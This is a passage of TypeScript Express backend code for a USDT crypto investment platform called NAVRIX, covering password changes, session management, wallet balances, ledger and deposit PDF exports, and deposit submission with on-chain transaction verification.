    res.clearCookie('navrix_refresh_token', { path: '/' });
    return sendSuccess(res, { loggedOut: true });
  }),
);

router.post(
  '/auth/change-password',
  requireAuth,
  asyncHandler(async (req, res) => {
    const { currentPassword, newPassword, confirmNewPassword } = req.body || {};
    const rawRefreshToken = req.cookies?.navrix_refresh_token;
    const keepRefreshTokenHash = rawRefreshToken ? hashToken(String(rawRefreshToken)) : null;

    const outcome = await applySecurePasswordChange({
      prisma,
      userId: req.userId!,
      currentPassword: typeof currentPassword === 'string' ? currentPassword : '',
      newPassword: typeof newPassword === 'string' ? newPassword : '',
      confirmNewPassword: typeof confirmNewPassword === 'string' ? confirmNewPassword : undefined,
      keepRefreshTokenHash,
    });

    if (!outcome.ok) {
      return sendError(res, outcome.code, outcome.message, outcome.status);
    }

    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: null,
      actorRole: req.user.role,
      action: AuditAction.USER_PASSWORD_CHANGED,
      targetType: 'USER',
      targetId: outcome.publicUid,
      oldValue: { hadPassword: outcome.hadExistingPassword },
      newValue: {
        passwordUpdated: true,
        revokedOtherSessions: outcome.revokedOtherSessions,
      },
      ipAddress: meta.ipAddress,
      userAgent: meta.userAgent,
      requestId: meta.requestId,
    });

    await notifyUser({
      userId: req.userId!,
      eventType: NotificationEventType.PASSWORD_CHANGED,
      title: 'Account Password Changed',
      message:
        outcome.revokedOtherSessions > 0
          ? `Your account password was updated and ${outcome.revokedOtherSessions} other active session(s) were signed out.`
          : 'Your account password was updated successfully.',
    });

    const baseUrl = getPublicPortalBaseUrl();
    const html = renderInstitutionalEmail({
      badge: 'Security Alert · Password Updated',
      badgeColor: '#f5b82e',
      title: 'Your NAVRIX Password Was Changed',
      subtitle: `Security confirmation for account ${outcome.publicUid}`,
      greeting: `Hello ${outcome.name || 'Investor'},`,
      introHtml:
        'This email confirms that the password for your <strong>NAVRIX</strong> account was just updated. For your protection, any other active device sessions have been signed out automatically.',
      rows: [
        { label: 'Account UID', value: outcome.publicUid, mono: true, accent: '#f5b82e' },
        { label: 'Email', value: outcome.email },
        { label: 'Updated At', value: new Date().toUTCString() },
        { label: 'Request IP', value: meta.ipAddress || 'Unknown', mono: true },
        {
          label: 'Other Sessions Revoked',
          value: String(outcome.revokedOtherSessions),
          accent: '#34d399',
        },
      ],
      ctaLabel: 'Review Profile & Security Settings',
      ctaUrl: `${baseUrl}/settings?tab=profile`,
      footerNote:
        'If you did not initiate this change, reset your password immediately from the login page and contact security support.',
    });

    dispatchHtmlEmail({
      to: outcome.email,
      subject: `[NAVRIX Security] Password Changed for ${outcome.publicUid}`,
      html,
    }).catch((err) => console.warn('[Password Change Email Error]:', err));

    return sendSuccess(res, {
      passwordChanged: true,
      revokedOtherSessions: outcome.revokedOtherSessions,
    });
  }),
);

router.get(
  '/auth/sessions',
  requireAuth,
  asyncHandler(async (req, res) => {
    const sessions = await prisma.userSession.findMany({
      where: {
        userId: req.userId,
        revokedAt: null,
        expiresAt: { gt: new Date() },
      },
      orderBy: { createdAt: 'desc' },
      select: {
        id: true,
        ipAddress: true,
        userAgent: true,
        createdAt: true,
        expiresAt: true,
      },
    });
    return sendSuccess(res, sessions);
  }),
);

router.delete(
  '/auth/sessions/:id',
  requireAuth,
  asyncHandler(async (req, res) => {
    await prisma.userSession.updateMany({
      where: {
        id: String(req.params.id),
        userId: req.userId,
        revokedAt: null,
      },
      data: { revokedAt: new Date() },
    });
    return sendSuccess(res, { revoked: true });
  }),
);

// =============================================================================
// 3. WALLET & DOUBLE-ENTRY LEDGER (/wallet)
// =============================================================================
router.get(
  '/wallet',
  requireAuth,
  asyncHandler(async (req, res) => {
    const userId = req.userId!;
    await processDueInvestmentMaturities(userId).catch(() => undefined);

    const [wallet, runtime, pendingDepositsAgg, pendingWithdrawalsAgg, interestAgg, recentLedger] =
      await Promise.all([
        prisma.wallet.findUnique({
          where: { userId_asset: { userId, asset: 'USDT' } },
        }),
        getRuntimeSettings(),
        prisma.deposit.aggregate({
          where: {
            userId,
            status: {
              in: [
                DepositStatus.PENDING_PAYMENT,
                DepositStatus.PAYMENT_SUBMITTED,
                DepositStatus.BLOCKCHAIN_DETECTED,
                DepositStatus.UNDER_REVIEW,
              ],
            },
          },
          _sum: { requestedAmount: true },
        }),
        prisma.withdrawal.aggregate({
          where: {
            userId,
            status: {
              in: [
                WithdrawalStatus.PENDING_REVIEW,
                WithdrawalStatus.APPROVED,
                WithdrawalStatus.PROCESSING,
              ],
            },
          },
          _sum: { amount: true },
        }),
        prisma.ledgerEntry.aggregate({
          where: {
            userId,
            transactionType: LedgerTransactionType.INTEREST,
          },
          _sum: { amount: true },
        }),
        prisma.ledgerEntry.findMany({
          where: { userId },
          orderBy: { createdAt: 'asc' },
          take: 60,
          select: {
            ledgerUid: true,
            transactionType: true,
            direction: true,
            amount: true,
            balanceAfter: true,
            createdAt: true,
          },
        }),
      ]);

    const available = wallet?.availableBalance ?? new Prisma.Decimal(0);
    const rawAvailProfit = (wallet as any)?.availableProfit ?? new Prisma.Decimal(0);
    const availableProfit = Prisma.Decimal.min(
      available,
      Prisma.Decimal.max(new Prisma.Decimal(0), rawAvailProfit),
    );
    const availablePrincipal = Prisma.Decimal.max(
      new Prisma.Decimal(0),
      available.minus(availableProfit),
    );
    const locked = wallet?.lockedBalance ?? new Prisma.Decimal(0);
    const lockedProfit = (wallet as any)?.lockedProfit ?? new Prisma.Decimal(0);
    const invested = wallet?.investedBalance ?? new Prisma.Decimal(0);
    const total = available.plus(locked).plus(invested);
    const totalCreditedProfit = interestAgg._sum.amount ?? new Prisma.Decimal(0);
    const withdrawnProfit = Prisma.Decimal.max(
      new Prisma.Decimal(0),
      totalCreditedProfit.minus(availableProfit).minus(lockedProfit),
    );

    const chartSeries = recentLedger.map((entry) => ({
      date: entry.createdAt.toISOString(),
      label: entry.createdAt.toISOString().slice(0, 10),
      balance: Number(entry.balanceAfter.toFixed(2)),
      type: entry.transactionType,
      uid: entry.ledgerUid,
    }));

    return sendSuccess(res, {
      asset: 'USDT',
      totalBalance: total.toFixed(2),
      totalAccountedAssets: total.toFixed(2),
      availableBalance: available.toFixed(2),
      availablePrincipal: availablePrincipal.toFixed(2),
      availableProfit: availableProfit.toFixed(2),
      lockedBalance: locked.toFixed(2),
      lockedProfit: lockedProfit.toFixed(2),
      investedBalance: invested.toFixed(2),
      lockedInvestmentCapital: invested.toFixed(2),
      pendingDeposits: (pendingDepositsAgg._sum.requestedAmount ?? new Prisma.Decimal(0)).toFixed(
        2,
      ),
      pendingWithdrawals: (pendingWithdrawalsAgg._sum.amount ?? new Prisma.Decimal(0)).toFixed(2),
      totalInterestEarned: totalCreditedProfit.toFixed(2),
      totalCreditedProfit: totalCreditedProfit.toFixed(2),
      withdrawnProfit: withdrawnProfit.toFixed(2),
      minWithdrawal: runtime.minWithdrawal,
      minProfitWithdrawal: await computeEffectiveMinProfitWithdrawal(
        prisma,
        req.userId!,
        runtime.minWithdrawal,
      ),
      chartSeries,
    });
  }),
);

router.get(
  '/wallet/ledger',
  requireAuth,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'amount', 'transactionType', 'balanceAfter'],
    });
    const where: Prisma.LedgerEntryWhereInput = { userId: req.userId! };
    if (pq.type) {
      where.transactionType = pq.type as LedgerTransactionType;
    }
    if (pq.q) {
      where.OR = [
        { ledgerUid: { contains: pq.q } },
        { referenceId: { contains: pq.q } },
        { description: { contains: pq.q } },
      ];
    }
    const createdAtRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (createdAtRange) where.createdAt = createdAtRange;

    const total = await prisma.ledgerEntry.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const skip = (pagination.page - 1) * pagination.limit;
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const effectiveSkip = pq.isPdfExport && pq.exportScope === 'all' ? 0 : skip;

    const items = await prisma.ledgerEntry.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip: effectiveSkip,
      take,
    });

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (pq.type) filters.push(`Type=${pq.type}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Immutable Double-Entry Ledger Report',
        subtitle: 'Personal Append-Only Wallet Journal',
        reportType: 'USER_LEDGER_REPORT',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: `navrix-ledger-${req.user.publicUid}`,
        columns: [
          { header: 'Ledger ID', width: 95, value: (r) => r.ledgerUid },
          { header: 'Type', width: 85, value: (r) => r.transactionType },
          {
            header: 'Amount',
            width: 95,
            align: 'right',
            value: (r) =>
              `${r.direction === 'CREDIT' ? '+' : '-'}${formatPdfAmount(r.amount, r.asset)}`,
          },
          {
            header: 'Before',
            width: 85,
            align: 'right',
            value: (r) => formatPdfAmount(r.balanceBefore, r.asset),
          },
          {
            header: 'After',
            width: 85,
            align: 'right',
            value: (r) => formatPdfAmount(r.balanceAfter, r.asset),
          },
          { header: 'Reference', width: 105, value: (r) => r.referenceId },
          { header: 'Description', width: 130, value: (r) => r.description || '—' },
          { header: 'Timestamp', width: 100, value: (r) => formatPdfTimestampUtc(r.createdAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-ledger-report');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

// =============================================================================
// 4. DEPOSITS (/deposits)
// =============================================================================
router.get(
  '/payment-methods',
  asyncHandler(async (_req, res) => {
    const active = await getActivePlatformWallets();
    return sendSuccess(res, active);
  }),
);

router.get(
  '/market-data/config',
  asyncHandler(async (_req, res) => {
    const config = await getMarketDataConfig();
    return sendSuccess(res, config);
  }),
);

router.get(
  '/deposits/config',
  asyncHandler(async (_req, res) => {
    const runtime = await getRuntimeSettings();
    const paymentMethods = await getActivePlatformWallets();
    const defaultWallet = await getDefaultPlatformWallet();
    const qr = await buildDepositQrPayload(
      defaultWallet.walletAddress,
      undefined,
      defaultWallet.symbol,
      defaultWallet.network,
      defaultWallet.paymentInstructions,
    );
    const plans = await prisma.investmentPlan.findMany({
      where: { isActive: true, isArchived: false },
      orderBy: { minAmount: 'asc' },
    });

    return sendSuccess(res, {
      depositsEnabled: runtime.depositsEnabled && !runtime.maintenanceMode,
      blockchainMode: runtime.blockchainMode,
      minDeposit: runtime.minDeposit,
      maxDeposit: runtime.maxDeposit,
      requiredConfirmations: runtime.requiredConfirmations,
      depositExpiryMinutes: runtime.depositExpiryMinutes,
      reviewSlaHours: runtime.reviewSlaHours,
      paymentMethods,
      defaultWallet,
      ...qr,
      plans,
    });
  }),
);

router.get(
  '/deposits',
  requireAuth,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'requestedAmount', 'status'],
    });
    const where: Prisma.DepositWhereInput = { userId: req.userId! };
    if (pq.status) where.status = pq.status as DepositStatus;
    if (pq.q) {
      where.OR = [
        { depositUid: { contains: pq.q } },
        { receivingAddress: { contains: pq.q } },
        { submission: { is: { transactionHash: { contains: pq.q } } } },
      ];
    }
    const createdAtRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (createdAtRange) where.createdAt = createdAtRange;

    if (!pq.isPaginated && !pq.isPdfExport) {
      const items = await prisma.deposit.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
        include: { submission: true, blockchainTx: true, investment: true },
      });
      return sendSuccess(res, items.map(formatDepositRecord));
    }

    const total = await prisma.deposit.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const skip = (pagination.page - 1) * pagination.limit;
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const effectiveSkip = pq.isPdfExport && pq.exportScope === 'all' ? 0 : skip;

    const rawItems = await prisma.deposit.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip: effectiveSkip,
      take,
      include: { submission: true, blockchainTx: true, investment: true },
    });
    const formatted = rawItems.map(formatDepositRecord);

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (pq.status) filters.push(`Status=${pq.status}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Deposit Transaction History Report',
        subtitle: 'Personal USDT Deposit Submissions & Verification Status',
        reportType: 'USER_DEPOSIT_HISTORY',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${formatted.length} of ${total})`
            : `Current Page ${pagination.page} (${formatted.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: formatted,
        filenamePrefix: `navrix-deposits-${req.user.publicUid}`,
        columns: [
          { header: 'Deposit ID', width: 95, value: (r) => r.depositUid },
          {
            header: 'Amount',
            width: 85,
            align: 'right',
            value: (r) => formatPdfAmount(r.verifiedAmount || r.requestedAmount, r.token || 'USDT'),
          },
          { header: 'Network', width: 85, value: (r) => r.networkLabel || r.network },
          {
            header: 'Destination',
            width: 85,
            value: (r) =>
              r.planCode === 'WALLET_ONLY' ? 'Wallet Principal' : r.planCode || 'Vault',
          },
          { header: 'Transaction Hash', width: 175, value: (r) => r.transactionHash || 'Pending' },
          { header: 'Status', width: 85, value: (r) => r.status },
          {
            header: 'Submitted / Created',
            width: 100,
            value: (r) => formatPdfTimestampUtc(r.submittedAt || r.createdAt),
          },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-deposit-history');
    }

    return sendSuccess(
      res,
      { items: formatted, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.post(
  '/deposits',
  requireAuth,
  upload.single('screenshot'),
  asyncHandler(async (req, res) => {
    const runtime = await getRuntimeSettings();
    if (runtime.maintenanceMode || !runtime.depositsEnabled) {
      return sendError(
        res,
        'DEPOSITS_TEMPORARILY_PAUSED',
        'New deposit requests are temporarily paused by platform administration.',
        503,
      );
    }

    const amount = Number(req.body?.amount);
    const rawPlanCode = req.body?.planCode ? String(req.body.planCode).trim() : undefined;
    const planCode = rawPlanCode === 'WALLET_ONLY' ? 'WALLET_ONLY' : rawPlanCode;
    const paymentMethodId = req.body?.paymentMethodId
      ? String(req.body.paymentMethodId).trim()
      : undefined;
    const rawTxHash = req.body?.transactionHash ? String(req.body.transactionHash).trim() : '';
    const hasTxHash = rawTxHash.length > 0;

    // Resolve target platform receiving wallet
    let targetWallet = await getDefaultPlatformWallet();
    if (paymentMethodId) {
      const allWallets = await getPlatformWallets();
      const match = allWallets.find((w) => w.id === paymentMethodId && w.isActive);
      if (match) {
        targetWallet = match;
      }
    }

    const minRequired = targetWallet.minDeposit || runtime.minDeposit;
    const maxRequired = targetWallet.maxDeposit || runtime.maxDeposit;

    if (!Number.isFinite(amount) || amount < minRequired || amount > maxRequired) {
      return sendError(
        res,
        'DEPOSIT_AMOUNT_OUT_OF_RANGE',
        `Deposit amount must be between ${minRequired} ${targetWallet.symbol} and ${maxRequired} ${targetWallet.symbol}.`,
        400,
      );
    }

    if (planCode && planCode !== 'WALLET_ONLY') {
      const plan = await prisma.investmentPlan.findUnique({ where: { code: planCode } });
      if (!plan || !plan.isActive || plan.isPaused || plan.isArchived) {
        return sendError(
          res,
          'INVALID_INVESTMENT_PLAN',
          'Selected investment plan does not exist or is currently paused.',
          400,
        );
      }
      if (!isPlanCompatibleWithAssetNetwork(plan, targetWallet.symbol, targetWallet.network)) {
        return sendError(
          res,
          'UNSUPPORTED_PLAN_NETWORK',
          `${plan.name} supports ${plan.supportedAssets} (${plan.supportedNetworks}). Please choose a supported deposit network.`,
          400,
        );
      }
    }

    // One-Step Submission: validate transaction hash + duplicates BEFORE creating deposit
    let normalizedHash: string | null = null;
    let submittedTxTime: Date | null = null;
    if (hasTxHash) {
      const upperNet = String(targetWallet.network || 'BEP20').toUpperCase();
      const isEvmNet =
        upperNet.includes('BEP') ||
        upperNet.includes('BSC') ||
        upperNet.includes('BNB') ||
        upperNet.includes('ERC') ||
        upperNet.includes('ETH') ||
        upperNet.includes('POLYGON') ||
        upperNet.includes('MATIC');
      if (isEvmNet) {
        const hashParse = bscTxHashSchema.safeParse(rawTxHash);
        if (!hashParse.success) {
          return sendError(
            res,
            'INVALID_TRANSACTION_HASH',
            hashParse.error.issues[0]?.message ||
              'Enter a valid 66-character EVM transaction hash (0x...).',
            400,
          );
        }
        normalizedHash = hashParse.data.toLowerCase();
      } else {
        const clean = rawTxHash.trim();
        if (!/^(0x)?[a-fA-F0-9]{64}$/.test(clean)) {
          return sendError(
            res,
            'INVALID_TRANSACTION_HASH',
            `Enter a valid 64-character ${targetWallet.network} transaction hash.`,
            400,
          );
        }
        normalizedHash = clean.toLowerCase();
      }

      const [dupSub, dupChain] = await Promise.all([
        prisma.paymentSubmission.findUnique({ where: { transactionHash: normalizedHash } }),
        prisma.blockchainTransaction.findUnique({ where: { transactionHash: normalizedHash } }),
      ]);
      if (dupSub || dupChain) {
        return sendError(
          res,
          'DUPLICATE_TRANSACTION_HASH',
          'This blockchain transaction hash has already been used for another deposit.',
          409,
        );
      }

      if (req.body?.submittedTxTime) {
        const parsedTime = new Date(String(req.body.submittedTxTime));
        if (!Number.isNaN(parsedTime.getTime())) {
          submittedTxTime = parsedTime;
        }
      }
    }

    let screenshotMeta: {
      storageKey: string;
      mimeType: string;
      sizeBytes: number;
    } | null = null;
    const uploadSource = req.file || decodeBase64Screenshot(req.body?.screenshotBase64);
    if (uploadSource) {
      screenshotMeta = await savePaymentScreenshot(uploadSource);
    }

    const now = new Date();
    const expiresAt = new Date(now.getTime() + runtime.depositExpiryMinutes * 60_000);
    const reviewDeadline = new Date(now.getTime() + runtime.reviewSlaHours * 3600_000);
    const requestedDecimal = new Prisma.Decimal(amount.toFixed(8));
    const meta = getRequestMeta(req);

    const deposit = await prisma.$transaction(async (tx) => {
      const depositUid = await nextReadableUid(tx, 'DEP', true);
      const created = await tx.deposit.create({
        data: {
          depositUid,
          userId: req.userId!,
          requestedAmount: requestedDecimal,
          token: targetWallet.symbol,
          network: targetWallet.network,
          receivingAddress: targetWallet.walletAddress,
          planCode: planCode || null,
          status: hasTxHash ? DepositStatus.PAYMENT_SUBMITTED : DepositStatus.PENDING_PAYMENT,
          submittedAt: hasTxHash ? now : null,
          reviewDeadline: hasTxHash ? reviewDeadline : null,
          cryptoAmount: requestedDecimal,
          cryptoCurrency: targetWallet.symbol,
          expiresAt,
        },
      });

      if (hasTxHash && normalizedHash) {
        await tx.paymentSubmission.create({
          data: {
            depositId: created.id,
            userId: req.userId!,
            transactionHash: normalizedHash,
            screenshotStorageKey: screenshotMeta?.storageKey || null,
            screenshotMimeType: screenshotMeta?.mimeType || null,
            screenshotSizeBytes: screenshotMeta?.sizeBytes || null,
            notes: req.body?.notes ? String(req.body.notes).trim().slice(0, 500) : null,
            submittedTxTime,
            submittedIp: meta.ipAddress,
          },
        });

        await notifyUser(
          {
            userId: req.userId!,
            eventType: NotificationEventType.DEPOSIT_SUBMITTED,
            title: 'Deposit Submitted for Verification',
            message: `Deposit ${depositUid} (${requestedDecimal.toFixed(2)} ${targetWallet.symbol}) has been submitted with tx ${normalizedHash.slice(0, 12)}... and queued for review.`,
            metadata: { depositUid },
          },
          tx,
        );
      }

      return created;
    });

    let finalDeposit = deposit as any;
    let verificationResult: any = null;

    if (hasTxHash && normalizedHash) {
      verificationResult = await verifyDepositOnChain({
        depositId: deposit.id,
        transactionHash: normalizedHash,
        expectedAmount: deposit.requestedAmount.toString(),
        expectedReceivingAddress: deposit.receivingAddress,
      });

      finalDeposit = await prisma.$transaction(async (tx) => {
        await tx.blockchainTransaction.upsert({
          where: { transactionHash: normalizedHash! },
          update: {
            verificationMode: verificationResult.mode,
            chainId: verificationResult.chainId,
            blockNumber: verificationResult.blockNumber,
            blockTimestamp: verificationResult.blockTimestamp,
            fromAddress: verificationResult.fromAddress,
            toAddress: verificationResult.toAddress,
            tokenContract: verificationResult.tokenContract,
            tokenAmount: verificationResult.tokenAmount
              ? new Prisma.Decimal(verificationResult.tokenAmount)
              : null,
            confirmationCount: verificationResult.confirmationCount,
            txSucceeded: verificationResult.txSucceeded,
            isValid: verificationResult.isValid,
            failureCode: verificationResult.failureCode || null,
            failureReason: verificationResult.failureReason || null,
            verifiedAt: new Date(),
          },
          create: {
            transactionHash: normalizedHash!,
            depositId: deposit.id,
            direction: 'INBOUND',
            verificationMode: verificationResult.mode,
            network: targetWallet.network || 'BNB_SMART_CHAIN',
            chainId: verificationResult.chainId,
            blockNumber: verificationResult.blockNumber,
            blockTimestamp: verificationResult.blockTimestamp,
            fromAddress: verificationResult.fromAddress,
            toAddress: verificationResult.toAddress,
            tokenContract: verificationResult.tokenContract,
            tokenAmount: verificationResult.tokenAmount
              ? new Prisma.Decimal(verificationResult.tokenAmount)
              : null,
            confirmationCount: verificationResult.confirmationCount,
            txSucceeded: verificationResult.txSucceeded,
            isValid: verificationResult.isValid,
            failureCode: verificationResult.failureCode || null,
            failureReason: verificationResult.failureReason || null,
          },
        });

        const nextStatus = verificationResult.isValid
          ? DepositStatus.UNDER_REVIEW
          : verificationResult.failureCode === 'INSUFFICIENT_CONFIRMATIONS' ||
              verificationResult.failureCode === 'RPC_ERROR'
            ? DepositStatus.UNDER_REVIEW
            : DepositStatus.FAILED_VERIFICATION;

        return tx.deposit.update({
          where: { id: deposit.id },
          data: { status: nextStatus },
          include: { submission: true, blockchainTx: true, investment: true },
        });
      });

      sendAdminDepositNotificationEmail({
        stage: 'PAYMENT_SUBMITTED',
        user: {
          publicUid: req.user.publicUid,
          name: req.user.name,
          email: req.user.email,
        },
        deposit: {
          depositUid: finalDeposit.depositUid,
          requestedAmount: finalDeposit.requestedAmount.toFixed(2),
          token: finalDeposit.token,
          network: finalDeposit.network,
          receivingAddress: finalDeposit.receivingAddress,
          planCode: finalDeposit.planCode,
          status: finalDeposit.status,
          transactionHash: normalizedHash,
          onChainValid: Boolean(verificationResult?.isValid),
        },
      }).catch((err) => console.warn('[Admin Deposit One-Step Email Error]:', err));
    } else {
      sendAdminDepositNotificationEmail({
        stage: 'ORDER_CREATED',
        user: {
          publicUid: req.user.publicUid,
          name: req.user.name,
          email: req.user.email,
        },
        deposit: {
          depositUid: deposit.depositUid,
          requestedAmount: deposit.requestedAmount.toFixed(2),
          token: deposit.token,
          network: deposit.network,
          receivingAddress: deposit.receivingAddress,
          planCode: deposit.planCode,
          status: deposit.status,
        },
      }).catch((err) => console.warn('[Admin Deposit Created Email Error]:', err));
    }

    const qr = await buildDepositQrPayload(
      deposit.receivingAddress,
      deposit.requestedAmount.toFixed(2),
      deposit.token,
      deposit.network,
      targetWallet.paymentInstructions,
    );

    invalidateUserPortfolioCache(req.userId);
    return sendSuccess(
      res,
      {
        ...formatDepositRecord(finalDeposit),
        paymentMethod: targetWallet,
        paymentInstructions: {
          ...qr,
          walletName: targetWallet.name,
          network: targetWallet.network,
          networkInstructions: targetWallet.paymentInstructions,
        },
        reviewNotice: BLOCKCHAIN_DEFAULTS.reviewSlaNotice,
      },
      201,
    );
  }),
);

router.get(
  '/deposits/:id',
  requireAuth,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const deposit = await prisma.deposit.findFirst({
      where: {
        userId: req.userId,
        OR: [{ depositUid: uidOrId }, { id: uidOrId }],
      },
      include: { submission: true, blockchainTx: true, investment: true },
    });

    if (!deposit) {
      return sendError(res, 'DEPOSIT_NOT_FOUND', 'Deposit record was not found.', 404);
    }

    const qr = await buildDepositQrPayload(
      deposit.receivingAddress,
      deposit.requestedAmount.toFixed(2),
    );

    return sendSuccess(res, {
      ...formatDepositRecord(deposit),
      paymentInstructions: qr,
    });
  }),
);

router.get(
  '/deposits/:id/screenshot',
  requireAuth,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const deposit = await prisma.deposit.findFirst({
      where: { OR: [{ depositUid: uidOrId }, { id: uidOrId }] },
      include: { submission: true },
    });

    if (!deposit || !deposit.submission?.screenshotStorageKey) {
      return sendError(res, 'SCREENSHOT_NOT_FOUND', 'No screenshot found.', 404);
    }

    if (deposit.userId !== req.userId && !isAdminRole(req.user.role)) {
      return sendError(res, 'FORBIDDEN', 'Unauthorized screenshot access.', 403);
    }

    const filePath = path.join(
      PRIVATE_UPLOAD_DIR,
      path.basename(deposit.submission.screenshotStorageKey),
    );
    const buffer = await fsPromises.readFile(filePath);
    res.setHeader('Content-Type', deposit.submission.screenshotMimeType || 'image/png');
    return res.send(buffer);
  }),
);

router.post(
  '/deposits/:id/submit-payment',
  requireAuth,
  upload.single('screenshot'),
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const hashParse = bscTxHashSchema.safeParse(req.body?.transactionHash);
    if (!hashParse.success) {
      return sendError(
        res,
        'INVALID_TRANSACTION_HASH',
        hashParse.error.issues[0]?.message ||
          'Enter a valid 66-character BNB Smart Chain transaction hash (0x...).',
        400,
      );
    }
    const normalizedHash = hashParse.data.toLowerCase();

    const deposit = await prisma.deposit.findFirst({
      where: {
        userId: req.userId,
        OR: [{ depositUid: uidOrId }, { id: uidOrId }],
      },
      include: { submission: true },
    });

    if (!deposit) {
      return sendError(res, 'DEPOSIT_NOT_FOUND', 'Deposit not found.', 404);
    }

    if (deposit.submission || deposit.status !== DepositStatus.PENDING_PAYMENT) {
      return sendError(
        res,
        'DEPOSIT_ALREADY_SUBMITTED',
        'Payment details have already been submitted for this deposit request.',
        409,
      );
    }

    if (deposit.expiresAt < new Date()) {
      await prisma.deposit.update({
        where: { id: deposit.id },
        data: { status: DepositStatus.EXPIRED },
      });
      return sendError(
        res,
        'DEPOSIT_EXPIRED',
        'This deposit request has expired. Please create a new deposit request.',
        409,
      );
    }

    const [dupSub, dupChain] = await Promise.all([
      prisma.paymentSubmission.findUnique({
        where: { transactionHash: normalizedHash },
      }),
      prisma.blockchainTransaction.findUnique({
        where: { transactionHash: normalizedHash },
      }),
    ]);
    if (dupSub || dupChain) {
      return sendError(
        res,
        'DUPLICATE_TRANSACTION_HASH',
        'This blockchain transaction hash has already been used.',
        409,
      );
    }

    let screenshotMeta: {
      storageKey: string;
      mimeType: string;
      sizeBytes: number;
    } | null = null;
    const uploadSource = req.file || decodeBase64Screenshot(req.body?.screenshotBase64);
    if (uploadSource) {
      screenshotMeta = await savePaymentScreenshot(uploadSource);
    }

    const runtime = await getRuntimeSettings();
    const submittedAt = new Date();
    const reviewDeadline = new Date(submittedAt.getTime() + runtime.reviewSlaHours * 3600_000);
    const meta = getRequestMeta(req);

    await prisma.$transaction(async (tx) => {
      await tx.paymentSubmission.create({
        data: {
          depositId: deposit.id,
          userId: req.userId!,
          transactionHash: normalizedHash,
          screenshotStorageKey: screenshotMeta?.storageKey || null,
          screenshotMimeType: screenshotMeta?.mimeType || null,
          screenshotSizeBytes: screenshotMeta?.sizeBytes || null,
          notes: req.body?.notes ? String(req.body.notes).trim() : null,
          submittedIp: meta.ipAddress,
        },
      });

      await tx.deposit.update({
        where: { id: deposit.id },
        data: {
          status: DepositStatus.PAYMENT_SUBMITTED,
          submittedAt,
          reviewDeadline,
        },
      });

      await notifyUser(
        {
          userId: req.userId!,
          eventType: NotificationEventType.DEPOSIT_SUBMITTED,
          title: 'Deposit Payment Submitted',
          message: `Your payment for ${deposit.depositUid} has been submitted and is under review.`,
          metadata: { depositUid: deposit.depositUid },
        },
        tx,
      );
    });

    const verification = await verifyDepositOnChain({
      depositId: deposit.id,
      transactionHash: normalizedHash,
      expectedAmount: deposit.requestedAmount.toString(),
      expectedReceivingAddress: deposit.receivingAddress,
    });

    const updatedDeposit = await prisma.$transaction(async (tx) => {
      await tx.blockchainTransaction.upsert({
        where: { transactionHash: normalizedHash },
        update: {
          verificationMode: verification.mode,
          chainId: verification.chainId,
          blockNumber: verification.blockNumber,
          blockTimestamp: verification.blockTimestamp,
          fromAddress: verification.fromAddress,
          toAddress: verification.toAddress,
          tokenContract: verification.tokenContract,
          tokenAmount: verification.tokenAmount
            ? new Prisma.Decimal(verification.tokenAmount)
            : null,
          confirmationCount: verification.confirmationCount,
          txSucceeded: verification.txSucceeded,
          isValid: verification.isValid,
          failureCode: verification.failureCode || null,
          failureReason: verification.failureReason || null,
          verifiedAt: new Date(),
        },
        create: {
          transactionHash: normalizedHash,
          depositId: deposit.id,
          direction: 'INBOUND',
          verificationMode: verification.mode,
          network: 'BNB_SMART_CHAIN',
          chainId: verification.chainId,
          blockNumber: verification.blockNumber,
          blockTimestamp: verification.blockTimestamp,
          fromAddress: verification.fromAddress,
          toAddress: verification.toAddress,
          tokenContract: verification.tokenContract,
          tokenAmount: verification.tokenAmount
            ? new Prisma.Decimal(verification.tokenAmount)
            : null,
          confirmationCount: verification.confirmationCount,
          txSucceeded: verification.txSucceeded,
          isValid: verification.isValid,
          failureCode: verification.failureCode || null,
          failureReason: verification.failureReason || null,
        },
      });

      if (verification.isValid) {
        await notifyUser(
          {
            userId: req.userId!,
            eventType: NotificationEventType.BLOCKCHAIN_TX_DETECTED,
            title: 'Blockchain Transaction Detected',
